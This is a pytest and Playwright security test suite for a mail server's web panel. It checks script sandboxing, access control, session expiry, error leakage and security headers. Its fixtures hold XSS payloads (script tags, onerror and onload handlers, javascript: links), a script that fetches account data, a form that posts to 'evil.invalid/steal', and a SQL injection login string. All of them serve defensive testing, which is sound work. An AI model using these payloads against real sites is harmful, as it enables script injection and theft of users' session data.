"""Stage 8 section 7: web UI security in a real browser (Playwright/Chromium). Hostile messages must never execute script in the panel origin."""
import os
import re
import sqlite3
import time

import pytest

from conftest import PW, make_user
from harness import Api, Server, make_message, send

pytest.importorskip("playwright.sync_api")
from playwright.sync_api import expect, sync_playwright  # noqa: E402

pytestmark = pytest.mark.area("ui")
CHROME = os.environ.get("CHROMIUM_PATH") or next((p for p in (
    "/opt/pw-browsers/chromium-1243/chrome-linux64/chrome", "/opt/pw-browsers/chromium/chrome-linux64/chrome") if os.path.exists(p)), None)
expect.set_options(timeout=10000)
XSS_SUBJECT = '<img src=x onerror="window.__pwn=1;document.title=1"><script>window.__pwn=2</script>'
XSS_NAME = '"><svg onload=window.__pwn=3>.txt'
XSS_HTML = ('<html><body><h1>hostile</h1><script>window.__pwn=4;parent.__pwn=5;fetch("/api/account/me").then(r=>r.text()).then(t=>{window.top.__stolen=t})</script>'
            '<img src=x onerror="window.top.__pwn=6"><a href="javascript:window.top.__pwn=7" id="jslink">click</a>'
            '<iframe src="javascript:window.top.__pwn=8"></iframe><form action="//evil.invalid/steal" id="f"><input name=a value=b></form>'
            '<meta http-equiv="refresh" content="0;url=http://evil.invalid/"><base href="http://evil.invalid/"><style>@import url(http://evil.invalid/x.css)</style></body></html>')


@pytest.fixture(scope="module")
def ui():
    s = Server().start()
    admin = s.admin()
    make_user(admin, "uia", "uia@s8.test"); make_user(admin, "uib", "uib@s8.test")
    send(s, make_message(sender="<script>window.__pwn=9</script>@evil.test", to=("uia@s8.test",), subject=XSS_SUBJECT, text="plain <b>x</b> <script>window.__pwn=10</script>",
                         html_body=XSS_HTML, attachments=[(XSS_NAME, b"<script>window.__pwn=11</script>", "text", "html")]), from_addr="hostile@evil.test")  # the server refuses the header text as an envelope address
    send(s, make_message(to=("uib@s8.test",), subject="UIB-ONLY-SECRET", text="secret of B"))
    Api.login(s, "uia", PW).wait_messages(1)
    yield s
    s.cleanup()


@pytest.fixture(scope="module")
def browser():
    with sync_playwright() as p:
        b = p.chromium.launch(executable_path=CHROME, args=["--no-sandbox"]) if CHROME else p.chromium.launch(args=["--no-sandbox"])
        yield b
        b.close()


def login(pg, base, user, pw):
    pg.goto(base + "/#/login")
    pg.fill("#login-username", user); pg.fill("#login-password", pw); pg.click("#login-submit")
    expect(pg.locator("#maintabs")).to_be_visible()


def new_page(browser):
    ctx = browser.new_context(viewport={"width": 1280, "height": 800}, accept_downloads=True)
    pg = ctx.new_page()
    pg.dialogs = []
    pg.on("dialog", lambda d: (pg.dialogs.append(d.message), d.dismiss()))
    pg.requests_out = []
    pg.on("request", lambda r: pg.requests_out.append(r.url))
    return ctx, pg


def test_hostile_message_never_executes_script_and_never_leaves_origin(browser, ui):
    ctx, pg = new_page(browser)
    login(pg, ui.base, "uia", PW)
    expect(pg.locator("#pane-messages .el-table__row").first).to_be_visible()
    pg.locator("#pane-messages .el-table__row").first.click()
    time.sleep(2.5)
    for tab in ("HTML", "Plain", "Headers", "Source", "Attachments"):
        loc = pg.locator("div[class*='el-tabs__item']:visible", has_text=re.compile(tab, re.I))
        if loc.count():
            loc.first.click(); time.sleep(0.6)
    pwn = pg.evaluate("() => ({pwn: window.__pwn ?? null, stolen: window.__stolen ?? null, title: document.title})")
    assert pwn["pwn"] is None and pwn["stolen"] is None, pwn
    assert not pg.dialogs, pg.dialogs
    assert not [u for u in pg.requests_out if "evil.invalid" in u], [u for u in pg.requests_out if "evil.invalid" in u]
    # the HTML body is shown in a sandboxed frame without allow-same-origin
    for fr in pg.locator("iframe").all():
        sb = fr.get_attribute("sandbox")
        if fr.get_attribute("data-preview") == "host":   # the empty page around the message: same origin, but no scripts
            assert "allow-scripts" not in sb and "allow-top-navigation" not in sb, sb
            sb = fr.content_frame.locator("#message").get_attribute("sandbox")
        assert sb is not None and "allow-same-origin" not in sb and "allow-top-navigation" not in sb, sb
    # clicking the javascript: link inside the frame does nothing to the panel
    for frame in pg.frames[1:]:
        try:
            frame.locator("#jslink").click(timeout=1500)
        except Exception:
            pass
    time.sleep(0.5)
    assert pg.evaluate("() => window.__pwn ?? null") is None and not pg.dialogs
    # the attachment name is escaped in the list
    html = pg.content()
    assert "<svg onload" not in html and "<img src=x onerror" not in html
    ctx.close()


def test_attachment_and_raw_endpoints_cannot_run_script_in_panel_origin(ui):
    a = Api.login(ui, "uia", PW)
    m = a.messages()["results"][0]
    att = a.get(f"/api/Messages/{m['id']}/attachments").json()[0]
    for path, kw in ((f"/api/Messages/{m['id']}/part/{att['partId']}/content", {}), (f"/api/Messages/{m['id']}/part/{att['partId']}/content", {"params": {"download": "true"}}),
                     (f"/api/Messages/{m['id']}/raw", {}), (f"/api/Messages/{m['id']}/html", {})):
        r = a.get(path, **kw)
        assert r.status_code == 200
        h = {k.lower(): v for k, v in r.headers.items()}
        assert h.get("x-content-type-options") == "nosniff", path
        ct = h.get("content-type", "")
        cd = h.get("content-disposition", "")
        if "text/html" in ct:  # an HTML attachment is never rendered inline in the panel origin
            assert cd.lower().startswith("attachment") or "sandbox" in h.get("content-security-policy", ""), (path, ct, cd, h.get("content-security-policy"))
    assert "\n" not in cd and "\r" not in cd


def test_session_expiry_in_browser_returns_to_login_without_data(browser, ui):
    ctx, pg = new_page(browser)
    login(pg, ui.base, "uib", PW)
    expect(pg.locator("#pane-messages .el-table__row").first).to_be_visible()
    con = sqlite3.connect(next((ui.dir / "data").rglob("qa.db")), timeout=10)
    uid = con.execute("SELECT Id FROM AppUsers WHERE UserName='uib'").fetchone()[0]
    con.execute("UPDATE WebSessions SET LastSeenAt='2000-01-01 00:00:00' WHERE UserId=?", (uid,))
    con.commit(); con.close()
    pg.reload(); pg.wait_for_load_state("networkidle")
    expect(pg.locator("#login-username")).to_be_visible()
    assert pg.locator("#maintabs").count() == 0
    assert "UIB-ONLY-SECRET" not in pg.content()
    pg.goto(ui.base + "/#/users"); pg.wait_for_load_state("networkidle")
    expect(pg.locator("#login-username")).to_be_visible()
    ctx.close()


def test_plain_user_cannot_reach_admin_screens_or_foreign_data_by_url(browser, ui):
    ctx, pg = new_page(browser)
    login(pg, ui.base, "uia", PW)
    for route in ("users", "relay-rules", "audit", "listeners", "tls-certificate", "diagnostics", "user-groups", "entra", "message-reads"):
        pg.goto(f"{ui.base}/#/{route}"); pg.wait_for_load_state("networkidle"); time.sleep(0.4)
        body = pg.inner_text("body")
        assert not re.search(r"Stack|Exception|   at ", body), (route, body[:200])
        assert "UIB-ONLY-SECRET" not in body and "uib" not in body.lower().replace("uia", ""), route
        # an admin table (user list) must not appear for a plain user
        assert pg.locator("button:has-text('New user'), button:has-text('Add user')").count() == 0, route
    api = pg.request.get(ui.base + "/api/admin/users")
    assert api.status in (401, 403)
    ctx.close()


def test_form_errors_are_shown_without_leaking_internals(browser, ui):
    ctx, pg = new_page(browser)
    pg.goto(ui.base + "/#/login")
    for u, p in (("uia", "wrong"), ("' OR 1=1 --", "x"), ("<script>1</script>", "x"), ("a" * 5000, "b" * 5000)):
        pg.fill("#login-username", u); pg.fill("#login-password", p)
        with pg.expect_response(lambda r: r.url.endswith("/api/account/login")):
            pg.click("#login-submit")
        # a refused sign-in clears the password, so the next one may be typed only after the page has shown the error and finished
        expect(pg.locator(".login-error").first).to_be_visible()
        expect(pg.locator("#login-submit.is-loading")).to_have_count(0)
        txt = pg.inner_text("body")
        assert not re.search(r"Exception|StackTrace|SQLite|   at |System\.", txt), txt[:300]
        assert pg.locator("#maintabs").count() == 0
    assert not pg.dialogs
    ctx.close()


def test_security_headers_on_panel_pages(ui):
    import requests
    for path in ("/", "/index.html", "/api/Version", "/setup"):
        r = requests.get(ui.base + path, timeout=15, allow_redirects=False)
        h = {k.lower(): v for k, v in r.headers.items()}
        assert h.get("x-content-type-options") == "nosniff", path
        assert "x-frame-options" in h or "frame-ancestors" in h.get("content-security-policy", "") or "content-security-policy-report-only" in h, path
        assert "server" not in h or "kestrel" not in h["server"].lower(), path
